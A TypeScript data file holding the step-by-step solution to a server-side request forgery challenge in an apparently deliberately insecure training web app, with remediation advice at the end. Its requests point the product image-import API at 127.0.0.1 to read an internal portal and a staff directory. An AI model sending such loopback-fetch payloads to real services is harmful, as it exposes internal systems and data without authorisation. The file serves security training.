import type {Solution} from './ChallengeSolutions.js';

export const api07Walkthrough:Solution={
  prerequisites:[],
  steps:[
    {
      title:'Locate the image import operation',
      explanation:'Sign in as Shop Admin, open product management and capture a product image-import request in Burp Suite. Send it to Repeater.',
      request:'POST /api/v1/products/1000/image/import HTTP/1.1',
      expected:'Identify the URL parameter sent to the API; the server retrieves the specified resource.'
    },
    {
      title:'Discover the internal portal',
      explanation:'Replace the image URL with the loopback address of the container.',
      request:'POST /api/v1/products/1000/image/import HTTP/1.1\nAuthorization: Bearer <ADMIN_TOKEN>\nContent-Type: application/json\n\n{"url":"http://127.0.0.1:80/"}',
      expected:'HTTP 200 with an HTML preview titled Super Insecure Tech Store Internal Portal. Note its Staff directory link pointing to /staff. No image is saved.'
    },
    {
      title:'Retrieve the internal staff directory',
      explanation:'Follow the discovered /staff path through the same image-import endpoint.',
      request:'POST /api/v1/products/1000/image/import HTTP/1.1\nAuthorization: Bearer <ADMIN_TOKEN>\nContent-Type: application/json\n\n{"url":"http://127.0.0.1:80/staff"}',
      expected:'HTTP 200. The preview contains JSON with four fictional North American employees, including Emily Carter (emily.carter@tech-store.com) and James Mitchell (james.mitchell@tech-store.com). image_saved remains false.'
    },
    {
      title:'Confirm the trust-boundary failure',
      explanation:'Compare the client-supplied URL with the location of the HTTP request performed by the backend.',
      expected:'The server used its internal network access to return staff-directory data that is not directly exposed through Docker.'
    }
  ],
  rootCause:'The importer fetches client-supplied HTTP/HTTPS URLs without excluding loopback or internal networks, and returns non-image content in preview.',
  remediation:'Allow only approved image hosts, reject loopback and private addresses, validate DNS resolution and redirects, and limit outbound network access.',
  afterFix:'Both http://127.0.0.1:80/ and http://127.0.0.1:80/staff must be rejected. Neither internal HTML nor staff JSON should appear in the API response.'
};
